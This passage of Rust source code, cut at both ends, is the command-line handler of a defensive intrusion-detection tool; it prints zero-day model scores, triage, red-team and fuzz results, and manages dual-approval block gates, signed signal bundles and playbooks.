        analyzer: securitai_ai::ZERODAY_ANALYZER_ID,
        model_version: analyzer.model_version(),
        trained_at: analyzer.trained_at(),
        event_id: event.event_id.to_string(),
        event_type: event.event_type.as_str(),
        applies,
        threshold,
        threshold_margin: score.attack_probability - threshold,
        attack_probability: score.attack_probability,
        sparse_attack_probability: score.sparse_attack_probability,
        dense_attack_probability: score.dense_attack_probability,
        matched_features: score.matched_features,
        document_bytes: score.document_bytes,
        predicted_stage: score.stage,
        stage_source: score.stage_source,
        stage_source_probability: score.stage_source_probability,
        positive,
        stage_probabilities: score
            .stage_probabilities
            .into_iter()
            .map(|(stage, probability)| ZeroDayStageProbability { stage, probability })
            .collect(),
    }
}

fn handle_zeroday_score(event_path: &Path, json: bool) -> Result<u8, Box<dyn std::error::Error>> {
    let analyzer = securitai_ai::ZeroDayAnalyzer::from_embedded()?;
    let event = load_zeroday_score_event(event_path)?;
    let report = build_zeroday_score_report(&analyzer, &event);
    if json {
        println!("{}", serde_json::to_string_pretty(&report)?);
        return Ok(EXIT_OK);
    }
    println!(
        "zero-day model   {} ({})",
        report.model_version, report.analyzer
    );
    println!(
        "trained at       {}",
        report.trained_at.unwrap_or("unknown")
    );
    println!(
        "event            {} ({})",
        report.event_id, report.event_type
    );
    println!("applies          {}", report.applies);
    println!("threshold        {:.6}", report.threshold);
    println!("attack prob      {:.6}", report.attack_probability);
    println!("threshold margin {:+.6}", report.threshold_margin);
    let verdict = if !report.applies {
        "not scored (unsupported event type)"
    } else if report.positive {
        "positive (attack >= threshold)"
    } else {
        "abstain (attack < threshold)"
    };
    println!("verdict          {verdict}");
    println!(
        "predicted stage  {} (source: {} p={:.6})",
        report.predicted_stage, report.stage_source, report.stage_source_probability
    );
    println!("stage probabilities (ensemble)");
    for item in &report.stage_probabilities {
        println!("  {:<16} {:.6}", item.stage, item.probability);
    }
    println!("diagnostics");
    println!("  sparse attack    {:.6}", report.sparse_attack_probability);
    println!("  dense attack     {:.6}", report.dense_attack_probability);
    println!("  matched n-grams  {}", report.matched_features);
    println!("  document bytes   {}", report.document_bytes);
    Ok(EXIT_OK)
}

fn handle_zeroday(
    db: Option<&Path>,
    command: Option<ZeroDayCommand>,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    let command = command.unwrap_or(ZeroDayCommand::Posture);
    if let ZeroDayCommand::Score { event } = &command {
        return handle_zeroday_score(event, json);
    }
    if let ZeroDayCommand::Restore { input, to, confirm } = &command {
        // Restore must not open (and thereby create) any database first.
        let message = restore_database_from_backup(input, to, *confirm)?;
        if json {
            println!(
                "{}",
                serde_json::to_string_pretty(&serde_json::json!({
                    "restored": to,
                    "source": input,
                    "message": message
                }))?
            );
        } else {
            println!("{message}");
            println!(
                "  start a server with --db {} to use the restored database",
                to.display()
            );
        }
        return Ok(EXIT_OK);
    }
    let engine = open_engine(db)?;
    match command {
        ZeroDayCommand::Posture => {
            let posture = engine.zeroday_posture()?;
            if json {
                println!("{}", serde_json::to_string_pretty(&posture)?);
                return Ok(EXIT_OK);
            }
            println!(
                "zero-day invariant posture  {}",
                time::format_rfc3339_millis(posture.generated_at)
            );
            println!("  {}", posture.summary);
            for layer in &posture.layers {
                println!(
                    "\n{:<9} {:<18} {}",
                    format!("[{}]", layer.status.as_str()),
                    layer.id,
                    layer.name
                );
                for control in &layer.controls {
                    println!("  + {control}");
                }
                for gap in &layer.gaps {
                    println!("  - {gap}");
                }
            }
            let metrics = &posture.metrics;
            println!("\nmetrics");
            println!(
                "  rules            {} enabled / {} total ({} invariant rules)",
                metrics.rules_enabled, metrics.rules_total, metrics.invariant_rules_enabled
            );
            println!(
                "  AI               {}",
                if metrics.ai_active {
                    "active"
                } else {
                    "inactive"
                }
            );
            println!(
                "  zero-day model   {}",
                if metrics.zero_day_model_active {
                    "active (embedded, hold-only)"
                } else {
                    "inactive"
                }
            );
            println!(
                "  source context   {}",
                if metrics.source_context_active {
                    "active (local app source, hold-only)"
                } else {
                    "inactive"
                }
            );
            println!(
                "  policy           hold>{:.0}, block confidence>={:.2}",
                metrics.hold_threshold, metrics.min_confidence_block
            );
            println!(
                "  block gate       {}",
                if metrics.block_gate_enabled {
                    "enabled (explicit corroboration required)"
                } else if metrics.block_gate_configured {
                    "configured but disabled"
                } else {
                    "disabled (hold-only default)"
                }
            );
            println!(
                "  detections       {} restrictive (block+hold stored)",
                metrics.restrictive_detections
            );
            println!(
                "  detection time   {}",
                metrics
                    .mean_detection_latency_ms
                    .map(|ms| format!("{ms:.0} ms (mean)"))
                    .unwrap_or_else(|| "n/a".to_string())
            );
            println!(
                "  contain time     {}",
                metrics
                    .mean_time_to_contain_ms
                    .map(|ms| format!("{ms:.0} ms (mean)"))
                    .unwrap_or_else(|| "n/a".to_string())
            );
            println!(
                "  oldest open      {}",
                metrics
                    .oldest_open_containment_ms
                    .map(|ms| format!("{ms} ms (containment not released)"))
                    .unwrap_or_else(|| "n/a".to_string())
            );
            println!(
                "  containment      {} open / {} total",
                metrics.containment_open, metrics.containment_total
            );
            println!(
                "  fleet blocklist  {} hash(es)",
                metrics.fleet_blocked_hashes
            );
            println!(
                "  audit chain      {} entries, {}",
                metrics.audit_entries,
                if metrics.audit_valid {
                    "verified"
                } else {
                    "BROKEN"
                }
            );
            Ok(EXIT_OK)
        }
        ZeroDayCommand::SelfCheck => {
            let report = engine.self_check()?;
            if json {
                println!("{}", serde_json::to_string_pretty(&report)?);
            } else {
                println!(
                    "zero-day invariant self-check  {}",
                    time::format_rfc3339_millis(report.checked_at)
                );
                for probe in &report.probes {
                    let matched = if probe.matched_rule_ids.is_empty() {
                        "(no rule matched)".to_string()
                    } else {
                        probe.matched_rule_ids.join(",")
                    };
                    println!(
                        "  {} {:<44} {:<13} risk {:>5.1}  expected >= {:<13} {}",
                        if probe.passed { "PASS" } else { "FAIL" },
                        probe.id,
                        probe.decision.as_str(),
                        probe.risk_score,
                        probe.expected_at_least.as_str(),
                        matched
                    );
                }
                println!("\n{}", report.summary);
            }
            Ok(if report.passed { EXIT_OK } else { EXIT_ERROR })
        }
        ZeroDayCommand::Triage { limit } => {
            let report = engine.review_queue(limit)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&report)?);
                return Ok(EXIT_OK);
            }
            println!(
                "zero-day triage queue  {}  ({} observe / {} review / {} deterministic)",
                time::format_rfc3339_millis(report.generated_at),
                report.counts.observe,
                report.counts.review,
                report.counts.deterministic
            );
            for item in &report.items {
                let gate_tags = if item.block_gate {
                    " [GATE BLOCK]"
                } else if item.block_ready {
                    " [BLOCK-READY]"
                } else {
                    ""
                };
                println!(
                    "  {:<13} {:<13} risk {:>5.1}  {:<18} {}{}",
                    item.tier.as_str(),
                    item.decision.as_str(),
                    item.risk_score,
                    item.event_type,
                    item.detection_id,
                    gate_tags
                );
                println!("    {}  [{}]", item.summary, item.recommended_action);
                if !item.evidence_classes.is_empty() {
                    println!("    evidence: {}", item.evidence_classes.join(", "));
                }
            }
            Ok(EXIT_OK)
        }
        ZeroDayCommand::Card { detection_id } => {
            let card = engine.judgment_card(&detection_id)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&card)?);
                return Ok(EXIT_OK);
            }
            println!("detection       {}", card.detection_id);
            println!(
                "decision        {} (tier: {}{})",
                card.decision.as_str(),
                card.tier.tier.as_str(),
                if card.tier.model_only {
                    ", model/context-only"
                } else {
                    ""
                }
            );
            println!(
                "risk            {:.1} (confidence {:.2}, uncertainty {:.2})",
                card.risk_score, card.confidence, card.uncertainty
            );
            println!("analysis        {}", card.analysis_source);
            println!(
                "block gate      {} (ready={}, classes=[{}])",
                if card.tier.block_gate {
                    "APPLIED"
                } else {
                    "not applied"
                },
                card.block_readiness.eligible,
                card.block_readiness.evidence_classes.join(", ")
            );
            println!("                {}", card.block_readiness.note);
            println!(
                "event           {}  {}",
                card.event_type, card.event_summary
            );
            println!("reason          {}", card.reason);
            if card.matched_rule_ids.is_empty() {
                println!("matched rules   none");
            } else {
                println!("matched rules   {}", card.matched_rule_ids.join(", "));
            }
            if let Some(grounding) = &card.source_grounding {
                println!(
                    "source route    {}  {}  sinks=[{}]  markers=[{}]",
                    grounding.route,
                    grounding.file,
                    grounding.sinks.join(","),
                    grounding.markers.join(",")
                );
            }
            println!("evidence        {} item(s)", card.evidence.len());
            for evidence in &card.evidence {
                println!("  - {}: {}", evidence.origin, evidence.detail);
            }
            println!("audit entries   {}", card.audit_entries);
            println!("next steps");
            for step in &card.review_steps {
                println!("  - {step}");
            }
            Ok(EXIT_OK)
        }
        ZeroDayCommand::Map { app_source } => {
            if let Some(path) = app_source.as_deref() {
                let context = securitai_runtime::SourceContext::analyze(path)?;
                engine.enable_source_context(context)?;
            }
            let exposure = engine.exposure_map()?;
            let Some(context) = exposure.source_context else {
                return Err(boxed_error(
                    "source context is not attached; start the proxy with --app-source <PATH>",
                ));
            };
            if json {
                println!("{}", serde_json::to_string_pretty(&context)?);
                return Ok(EXIT_OK);
            }
            println!(
                "source API map  {} file(s), {} route(s), {} sink(s){}",
                context.report.files_scanned,
                context.report.routes,
                context.report.sinks,
                if context.report.truncated {
                    " [truncated]"
                } else {
                    ""
                }
            );
            for route in &context.routes {
                println!(
                    "  {:<6} w={:<2} {:<28} {}  sinks=[{}]",
                    route.priority,
                    route.sink_weight,
                    route.route,
                    route.file,
                    route.sinks.join(",")
                );
            }
            println!("canaries ({})", context.canaries.len());
            for canary in &context.canaries {
                println!("  {}  <- {}", canary.path, canary.route);
            }
            Ok(EXIT_OK)
        }
        ZeroDayCommand::Exposure {
            app_source,
            advisory_feed,
            feed_key,
            max_feed_age_days,
            expiring_hours,
        } => {
            if let Some(path) = app_source.as_deref() {
                let context = securitai_runtime::SourceContext::analyze(path)?;
                engine.enable_source_context(context)?;
            }
            let advisory_raw = match advisory_feed.as_deref() {
                Some(path) => Some(std::fs::read_to_string(path)?),
                None => None,
            };
            if advisory_raw.is_some() && feed_key.is_some() {
                // key is read below
            }
            let key = read_key_bytes(feed_key.as_deref())?;
            let report = engine.exposure_map_with_advisories(
                advisory_raw.as_deref(),
                key.as_deref(),
                max_feed_age_days,
                expiring_hours,
            )?;
            if json {
                println!("{}", serde_json::to_string_pretty(&report)?);
                return Ok(EXIT_OK);
            }
            println!(
                "exposure map  {}",
                time::format_rfc3339_millis(report.generated_at)
            );
            match &report.source_context {
                Some(context) => {
                    println!(
                        "source        {} route(s), {} canary route(s), {} reachable data flow(s)",
                        context.routes.len(),
                        context.canaries.len(),
                        context.data_flows.len()
                    );
                    for item in &report.priorities {
                        println!(
                            "  {:<6} w={:<2} {:<28} {}  sinks=[{}]",
                            item.priority,
                            item.sink_weight,
                            item.route,
                            item.file,
                            item.sinks.join(",")
                        );
                    }
                    for flow in context.data_flows.iter().take(8) {
                        println!(
                            "  flow    {} -> {}:{} [{}] via {}",
                            flow.route, flow.file, flow.line, flow.sink, flow.variable
                        );
                    }
                    if context.data_flows.len() > 8 {
                        println!("  ... {} more flow(s)", context.data_flows.len() - 8);
                    }
                }
                None => println!("source        not attached (optional)"),
            }
            if report.virtual_patches.is_empty() {
                println!("virtual patch none");
            } else {
                println!("virtual patches ({})", report.virtual_patches.len());
                for patch in &report.virtual_patches {
                    println!(
                        "  {}  {:.1}h remaining{}  {}",
                        patch.rule_id,
                        patch.hours_remaining.max(0.0),
                        if patch.expired { " [EXPIRED]" } else { "" },
                        patch.name
                    );
                }
            }
            if !report.patch_alerts.is_empty() {
                println!("patch alerts ({})", report.patch_alerts.len());
                for alert in &report.patch_alerts {
                    println!("  ! {alert}");
                }
            }
            if let Some(advisories) = &report.advisories {
                println!(
                    "advisories    {} match(es) from {} advisor(ies) ({} VEX-excluded, feed age {:.1}h, signed={})",
                    advisories.matches.len(),
                    advisories.advisories_total,
                    advisories.vex_excluded,
                    advisories.feed_age_hours,
                    advisories.signed
                );
                for matched in &advisories.matches {
                    println!(
                        "  {:<14} {} {}  fixed={}  [{}] {}",
                        matched.advisory_id,
                        matched.package,
                        matched.version,
                        matched.fixed.as_deref().unwrap_or("unknown"),
                        matched.severity,
                        matched.summary
                    );
                }
            }
            println!("sbom          {} component(s)", report.sbom.components);
            println!("limitations");
            for limitation in &report.limitations {
                println!("  - {limitation}");
            }
            Ok(EXIT_OK)
        }
        ZeroDayCommand::Drift => {
            let report = engine.drift_report();
            if json {
                println!("{}", serde_json::to_string_pretty(&report)?);
                return Ok(EXIT_OK);
            }
            println!(
                "hybrid drift    status={}  observations={}/{}",
                report.status, report.observations, report.window
            );
            println!(
                "                positives={}  disagreements={} ({:.1}%)  mean={:.3}  max={:.3}",
                report.positives,
                report.disagreements,
                report.disagreement_rate * 100.0,
                report.mean_disagreement,
                report.max_disagreement
            );
            if !report.stages.is_empty() {
                let stages: Vec<String> = report
                    .stages
                    .iter()
                    .map(|(stage, count)| format!("{stage}={count}"))
                    .collect();
                println!("                stages {}", stages.join(" "));
            }
            for note in &report.notes {
                println!("  - {note}");
            }
            Ok(EXIT_OK)
        }
        ZeroDayCommand::Redteam => {
            let report = engine.redteam_report()?;
            if json {
                println!("{}", serde_json::to_string_pretty(&report)?);
                return Ok(if report.passed { EXIT_OK } else { EXIT_ERROR });
            }
            println!(
                "local red-team  {}  read-only={}  passed={}",
                time::format_rfc3339_millis(report.generated_at),
                report.read_only,
                report.passed
            );
            println!(
                "attacks         {}/{} detected (recall {})",
                report.attack_detected,
                report.attack_cases,
                report
                    .attack_recall
                    .map(|value| format!("{:.1}%", value * 100.0))
                    .unwrap_or_else(|| "n/a".to_string())
            );
            println!(
                "benign          {} false positive(s) of {}",
                report.benign_false_positives, report.benign_cases
            );
            println!(
                "latency         p50={} p95={}",
                report
                    .p50_us
                    .map(|value| format!("{value:.0} us"))
                    .unwrap_or_else(|| "n/a".to_string()),
                report
                    .p95_us
                    .map(|value| format!("{value:.0} us"))
                    .unwrap_or_else(|| "n/a".to_string())
            );
            for family in &report.families {
                if family.attack_cases > 0 {
                    println!(
                        "  {:<14} attacks {}/{}",
                        family.family, family.attack_detected, family.attack_cases
                    );
                } else {
                    println!(
                        "  {:<14} benign  {} (FP {})",
                        family.family, family.benign_cases, family.benign_false_positives
                    );
                }
            }
            for case in report.cases.iter().filter(|case| !case.passed) {
                println!(
                    "  FAIL {:<36} {}  risk {:.1}",
                    case.id,
                    case.decision.as_str(),
                    case.risk_score
                );
            }
            for note in &report.notes {
                println!("  - {note}");
            }
            Ok(if report.passed { EXIT_OK } else { EXIT_ERROR })
        }
        ZeroDayCommand::Survival => {
            let report = engine.defense_budget()?;
            if json {
                println!("{}", serde_json::to_string_pretty(&report)?);
                return Ok(EXIT_OK);
            }
            println!("survival mode   {}", report.mode.as_str());
            for reason in &report.reasons {
                println!("  - {reason}");
            }
            println!(
                "components      rules={} ai={} zero_day={} source_context={} signals={} ({})",
                report.rules_enabled,
                report.ai_active,
                report.zero_day_active,
                report.source_context_active,
                report.signals_active,
                report.signal_items
            );
            println!(
                "budgets         detect<= {} ms  contain<= {} ms  open<= {} ms",
                report.targets.detect_ms,
                report.targets.contain_ms,
                report.targets.open_containment_ms
            );
            println!(
                "detection       {}  within={}",
                report
                    .mean_detection_latency_ms
                    .map(|value| format!("{value:.0} ms"))
                    .unwrap_or_else(|| "n/a".to_string()),
                report
                    .detection_within_budget
                    .map(|value| value.to_string())
                    .unwrap_or_else(|| "n/a".to_string())
            );
            println!(
                "containment     {}  within={}",
                report
                    .mean_time_to_contain_ms
                    .map(|value| format!("{value:.0} ms"))
                    .unwrap_or_else(|| "n/a".to_string()),
                report
                    .containment_within_budget
                    .map(|value| value.to_string())
                    .unwrap_or_else(|| "n/a".to_string())
            );
            println!(
                "oldest open     {}",
                report
                    .oldest_open_containment_ms
                    .map(|value| format!("{value} ms"))
                    .unwrap_or_else(|| "n/a".to_string())
            );
            println!("playbook");
            for step in &report.playbook {
                println!("  - {step}");
            }
            println!("notes");
            for note in &report.notes {
                println!("  - {note}");
            }
            Ok(EXIT_OK)
        }
        ZeroDayCommand::BlockGate { command } => match command {
            BlockGateCommand::Status { limit } => {
                let status = engine.block_gate_status(limit)?;
                if json {
                    println!("{}", serde_json::to_string_pretty(&status)?);
                    return Ok(EXIT_OK);
                }
                println!(
                    "block gate      {}  (configured={}, policy {} v{})",
                    if status.enabled {
                        "ENABLED"
                    } else {
                        "disabled"
                    },
                    status.configured,
                    status.policy_id,
                    status.policy_version
                );
                println!(
                    "thresholds      min_evidence={}  min_risk={:.1}  min_confidence={:.2}",
                    status.config.min_evidence,
                    status.config.min_risk,
                    status.config.min_confidence
                );
                println!("evidence classes");
                for class in &status.evidence_classes {
                    println!("  - {class}");
                }
                println!(
                    "recent gate blocks  {} (window {})",
                    status.recent_gate_block_count, status.recent_limit
                );
                for block in &status.recent_gate_blocks {
                    println!(
                        "  {}  {:<18} risk {:>5.1}  classes=[{}]",
                        block.detection_id,
                        block.event_type,
                        block.risk_score,
                        block.evidence_classes.join(", ")
                    );
                }
                println!("limitations");
                for note in &status.limitations {
                    println!("  - {note}");
                }
                Ok(EXIT_OK)
            }
            BlockGateCommand::Enable {
                min_evidence,
                min_risk,
                min_confidence,
                by,
                second,
            } => {
                let passphrase = approval_passphrase_from_env()?;
                let config = engine.enable_block_gate_with_approval(
                    securitai_runtime::BlockGatePolicy {
                        enabled: true,
                        min_evidence,
                        min_risk,
                        min_confidence,
                    },
                    &by,
                    &second,
                    passphrase.as_deref(),
                )?;
                if json {
                    println!(
                        "{}",
                        serde_json::to_string_pretty(&serde_json::json!({
                            "enabled": true,
                            "by": by,
                            "second": second,
                            "config": config
                        }))?
                    );
                } else {
                    println!(
                        "block gate ENABLED after two-account approval (+ passphrase factor when configured)"
                    );
                    println!(
                        "  min_evidence={} min_risk={:.1} min_confidence={:.2}",
                        config.min_evidence, config.min_risk, config.min_confidence
                    );
                    println!("  only hold decisions with >=2 independent classes and a deterministic anchor can become block");
                }
                Ok(EXIT_OK)
            }
            BlockGateCommand::Disable { by, second } => {
                let passphrase = approval_passphrase_from_env()?;
                engine.disable_block_gate_with_approval(&by, &second, passphrase.as_deref())?;
                if json {
                    println!(
                        "{}",
                        serde_json::to_string_pretty(&serde_json::json!({
                            "enabled": false,
                            "by": by,
                            "second": second
                        }))?
                    );
                } else {
                    println!(
                        "block gate DISABLED; model/context/signal evidence is hold-only again"
                    );
                }
                Ok(EXIT_OK)
            }
        },
        ZeroDayCommand::Signals { command } => {
            match command {
                SignalCommand::Export {
                    out,
                    days,
                    key,
                    min_hits,
                } => {
                    let key = read_key_bytes(key.as_deref())?;
                    let bundle = engine.export_signal_bundle_with_min_hits(
                        days,
                        key.as_deref(),
                        min_hits,
                    )?;
                    if let Some(parent) = out.parent() {
                        if !parent.as_os_str().is_empty() {
                            std::fs::create_dir_all(parent)?;
                        }
                    }
                    std::fs::write(&out, serde_json::to_string_pretty(&bundle)?)?;
                    if json {
                        println!(
                            "{}",
                            serde_json::to_string_pretty(&serde_json::json!({
                                "out": out,
                                "items": bundle.items.len(),
                                "expires_at": bundle.expires_at,
                                "signed": bundle.signature.is_some(),
                                "min_hits": min_hits.clamp(1, 100)
                            }))?
                        );
                    } else {
                        println!(
                            "signal bundle exported: {} item(s), signed={}, expires {}",
                            bundle.items.len(),
                            bundle.signature.is_some(),
                            time::format_rfc3339_millis(bundle.expires_at)
                        );
                        println!("  {}", out.display());
                    }
                }
                SignalCommand::Import { input, key, apply } => {
                    let raw = std::fs::read_to_string(&input)?;
                    let key = read_key_bytes(key.as_deref())?;
                    let report = engine.import_signal_bundle(&raw, key.as_deref(), apply)?;
                    if json {
                        println!("{}", serde_json::to_string_pretty(&report)?);
                    } else {
                        println!(
                            "signal bundle {}: {}",
                            if report.applied { "applied" } else { "preview" },
                            report.summary
                        );
                        println!(
                            "  items={}  signed={}  expires {}",
                            report.items,
                            report.signed,
                            time::format_rfc3339_millis(report.expires_at)
                        );
                        for (kind, count) in &report.by_kind {
                            println!("  {kind:<18} {count}");
                        }
                        if !report.applied {
                            println!("  pass --apply to store these hashes locally");
                        }
                    }
                }
                SignalCommand::Publish {
                    out_dir,
                    days,
                    key,
                    min_hits,
                } => {
                    let key = read_key_bytes(Some(key.as_path()))?;
                    let path =
                        engine.publish_signal_bundle(&out_dir, days, key.as_deref(), min_hits)?;
                    if json {
                        println!(
                            "{}",
                            serde_json::to_string_pretty(&serde_json::json!({
                                "path": path,
                                "directory": out_dir,
                                "days": days,
                                "min_hits": min_hits.clamp(1, 100),
                                "signed": true
                            }))?
                        );
                    } else {
                        println!("signed signal bundle published to {}", path.display());
                        println!(
                            "  directory {}  ttl {days} day(s)  min_hits {}",
                            out_dir.display(),
                            min_hits.clamp(1, 100)
                        );
                    }
                }
                SignalCommand::Fetch { dir, key, apply } => {
                    let key = read_key_bytes(key.as_deref())?;
                    let report = engine.fetch_signal_directory(&dir, key.as_deref(), apply)?;
                    if json {
                        println!("{}", serde_json::to_string_pretty(&report)?);
                    } else {
                        println!(
                            "signal feed {}: {}",
                            if apply { "applied" } else { "preview" },
                            report.summary
                        );
                        for entry in &report.entries {
                            let state = match (&entry.error, entry.applied, entry.skipped_seen) {
                                (Some(error), _, _) => format!("INVALID: {error}"),
                                (None, true, _) => "applied".to_string(),
                                (None, false, true) => "already seen".to_string(),
                                (None, false, false) => "valid (preview)".to_string(),
                            };
                            println!(
                                "  {:<48} items={:<4} signed={:<5} {}",
                                entry.file, entry.items, entry.signed, state
                            );
                        }
                        if !apply {
                            println!("  pass --apply to merge validated bundles locally");
                        }
                    }
                }
                SignalCommand::Revoke {
                    kind,
                    hash,
                    by,
                    feed,
                    key,
                    days,
                } => {
                    let status = engine.revoke_signal(&kind, &hash, &by)?;
                    let published = match feed.as_deref() {
                        Some(dir) => {
                            let key_bytes = read_key_bytes(key.as_deref())?.ok_or_else(|| {
                                boxed_error("--feed needs --key to sign the revocation list")
                            })?;
                            Some(engine.publish_revocation_list(
                                dir,
                                days,
                                Some(key_bytes.as_slice()),
                            )?)
                        }
                        None => None,
                    };
                    if json {
                        println!(
                            "{}",
                            serde_json::to_string_pretty(&serde_json::json!({
                                "status": status,
                                "published": published,
                            }))?
                        );
                    } else {
                        println!(
                            "signal revoked: {}:{} (active items {}, revoked {})",
                            kind,
                            hash.to_ascii_lowercase(),
                            status.items,
                            status.revoked
                        );
                        if let Some(path) = published {
                            println!("  signed revocation list written to {}", path.display());
                        }
                    }
                }
            }
            Ok(EXIT_OK)
        }
        ZeroDayCommand::Approval { command } => {
            match command {
                ApprovalCommand::SetPassphrase { stdin } => {
                    let passphrase = if stdin {
                        let mut line = String::new();
                        std::io::BufRead::read_line(&mut std::io::stdin().lock(), &mut line)?;
                        line.trim_end_matches(['\r', '\n']).to_string()
                    } else {
                        std::env::var("SECURITAI_APPROVAL_PASSPHRASE").map_err(|_| {
                            boxed_error(
                                "set SECURITAI_APPROVAL_PASSPHRASE or pass --stdin to read the passphrase",
                            )
                        })?
                    };
                    if passphrase.trim().is_empty() {
                        return Err(boxed_error("approval passphrase must not be empty"));
                    }
                    engine.set_approval_passphrase(&passphrase)?;
                    if json {
                        println!(
                            "{}",
                            serde_json::to_string_pretty(&serde_json::json!({
                                "passphrase_configured": true,
                                "stored": "argon2id hash only"
                            }))?
                        );
                    } else {
                        println!("approval passphrase configured (Argon2id hash stored; passphrase not stored)");
                    }
                }
                ApprovalCommand::ClearPassphrase => {
                    let existed = engine.clear_approval_passphrase()?;
                    if json {
                        println!(
                            "{}",
                            serde_json::to_string_pretty(&serde_json::json!({
                                "cleared": existed
                            }))?
                        );
                    } else if existed {
                        println!("approval passphrase cleared; dual control falls back to two local accounts");
                    } else {
                        println!("no approval passphrase was configured");
                    }
                }
                ApprovalCommand::Status => {
                    let status = engine.approval_status()?;
                    if json {
                        println!("{}", serde_json::to_string_pretty(&status)?);
                    } else {
                        println!(
                            "passphrase factor   {}",
                            if status.passphrase_configured {
                                "configured (required for dual-control updates)"
                            } else {
                                "not configured (two local accounts only)"
                            }
                        );
                        println!("passphrase env      {}", status.passphrase_env);
                        println!("break-glass env     {}", status.break_glass_token_env);
                        println!(
                            "pending post-reviews {} break-glass token(s)",
                            status.pending_break_glass_reviews
                        );
                    }
                }
            }
            Ok(EXIT_OK)
        }
        ZeroDayCommand::Feedback { command } => {
            match command {
                FeedbackCommand::Set {
                    detection_id,
                    label,
                    analyst,
                    note,
                } => {
                    let record = engine.record_feedback(&detection_id, &label, &analyst, &note)?;
                    if json {
                        println!("{}", serde_json::to_string_pretty(&record)?);
                    } else {
                        println!(
                            "feedback recorded: {} -> {} (by {}, {})",
                            record.detection_id,
                            record.label,
                            record.analyst,
                            time::format_rfc3339_millis(record.created_at)
                        );
                    }
                }
                FeedbackCommand::List { limit } => {
                    let records = engine.list_feedback(limit)?;
                    let counts = engine.feedback_counts()?;
                    if json {
                        println!(
                            "{}",
                            serde_json::to_string_pretty(&serde_json::json!({
                                "feedback": records,
                                "counts": counts,
                            }))?
                        );
                    } else if records.is_empty() {
                        println!("no analyst feedback recorded");
                    } else {
                        println!(
                            "analyst feedback (total {}, confirmed_threat={}, false_positive={}, needs_more_info={})",
                            counts.total,
                            counts.by_label.get("confirmed_threat").copied().unwrap_or(0),
                            counts.by_label.get("false_positive").copied().unwrap_or(0),
                            counts.by_label.get("needs_more_info").copied().unwrap_or(0)
                        );
                        for item in &records {
                            println!(
                                "  {}  {:<16} {:<16} {}",
                                time::format_rfc3339_millis(item.created_at),
                                item.label,
                                item.analyst,
                                item.detection_id
                            );
                            if !item.note.is_empty() {
                                println!("    note: {}", item.note);
                            }
                        }
                    }
                }
            }
            Ok(EXIT_OK)
        }
        ZeroDayCommand::Playbook { command } => {
            match command {
                PlaybookCommand::RunPatch {
                    rule,
                    ttl_hours,
                    by,
                    second,
                    dry_run,
                } => {
                    let parsed = parse_patch_rule(&rule)?;
                    let passphrase = approval_passphrase_from_env()?;
                    let run = engine.run_virtual_patch_playbook(
                        parsed,
                        ttl_hours,
                        &by,
                        &second,
                        passphrase.as_deref(),
                        dry_run,
                    )?;
                    if json {
                        println!("{}", serde_json::to_string_pretty(&run)?);
                    } else {
                        println!(
                            "playbook run {} [{}]{}: {} -> {}",
                            run.run_id,
                            run.status,
                            if dry_run { " (dry-run)" } else { "" },
                            run.action,
                            run.target
                        );
                        println!(
                            "  approved by {} and {} at {}",
                            run.created_by,
                            run.second_approver,
                            time::format_rfc3339_millis(run.created_at)
                        );
                    }
                }
                PlaybookCommand::RunHostsBlock {
                    domains,
                    hosts_file,
                    by,
                    second,
                    dry_run,
                } => {
                    let passphrase = approval_passphrase_from_env()?;
                    let run = engine.run_hosts_block_playbook(
                        domains,
                        hosts_file,
                        &by,
                        &second,
                        passphrase.as_deref(),
                        dry_run,
                    )?;
                    if json {
                        println!("{}", serde_json::to_string_pretty(&run)?);
                    } else {
                        println!(
                            "playbook run {} [{}]{}: {} -> {}",
                            run.run_id,
                            run.status,
                            if dry_run { " (dry-run)" } else { "" },
                            run.action,
                            run.target
                        );
                        println!(
                            "  approved by {} and {} at {}",
                            run.created_by,
                            run.second_approver,
                            time::format_rfc3339_millis(run.created_at)
                        );
                    }
                }
                PlaybookCommand::List { limit } => {
                    let runs = engine.list_playbook_runs(limit)?;
                    if json {
                        println!(
                            "{}",
                            serde_json::to_string_pretty(
                                &serde_json::json!({ "playbook_runs": runs })
                            )?
                        );
                    } else if runs.is_empty() {
                        println!("no playbook runs recorded");
                    } else {
                        for run in &runs {
                            println!(
                                "{}  [{}]  {} -> {}  by {}+{}  {}",
                                run.run_id,
                                run.status,
                                run.action,
                                run.target,
                                run.created_by,
                                run.second_approver,
                                time::format_rfc3339_millis(run.created_at)
                            );
                        }
                    }
                }
                PlaybookCommand::Rollback {
                    run_id,
                    operator,
                    reason,
                } => {
                    let run = engine.rollback_playbook_run(&run_id, &operator, &reason)?;
                    if json {
                        println!("{}", serde_json::to_string_pretty(&run)?);
                    } else {
                        println!(
                            "playbook run {} rolled back by {}: {}",
                            run.run_id, operator, run.target
                        );
                    }
                }
            }
            Ok(EXIT_OK)
        }
        ZeroDayCommand::Fuzz {
            iterations,
            seed,
            min_recall,
            fail_on_benign_block,
        } => {
            if let Some(threshold) = min_recall {
                if !(0.0..=1.0).contains(&threshold) {
                    return Err(boxed_error("--min-recall must be within 0..=1"));
                }
            }
            let report = engine.fuzz_report(iterations, seed)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&report)?);
            } else {
                println!(
                    "mutation fuzz  seed={}  iterations={}  read_only={}",
                    report.seed, report.iterations, report.read_only
                );
                println!(
                    "  attacks detected {}/{}  recall {}",
                    report.attack_detected,
                    report.attack_cases,
                    report
                        .attack_recall
                        .map(|value| format!("{:.2}", value * 100.0) + "%")
                        .unwrap_or_else(|| "n/a".to_string())
                );
                println!(
                    "  benign restricted {}/{}  fpr {}",
                    report.benign_false_positives,
                    report.benign_cases,
                    report
                        .benign_fpr
                        .map(|value| format!("{:.2}", value * 100.0) + "%")
                        .unwrap_or_else(|| "n/a".to_string())
                );
                println!("  mean duration {:.0} us", report.mean_duration_us);
                for note in &report.notes {
                    println!("  note: {note}");
                }
            }
            let mut exit = EXIT_OK;
            if let Some(threshold) = min_recall {
                if report.attack_recall.unwrap_or(0.0) < threshold {
                    eprintln!(
                        "fuzz gate failed: attack recall {:.3} is below --min-recall {:.3}",
                        report.attack_recall.unwrap_or(0.0),
                        threshold
                    );
                    exit = EXIT_ERROR;
                }
            }
            if fail_on_benign_block && report.benign_false_positives > 0 {
                eprintln!(
                    "fuzz gate failed: {} benign mutation(s) were restricted",
                    report.benign_false_positives
                );
                exit = EXIT_ERROR;
            }
            Ok(exit)
        }
        ZeroDayCommand::Backup { out } => {
            let path = engine.storage().backup(&out)?;
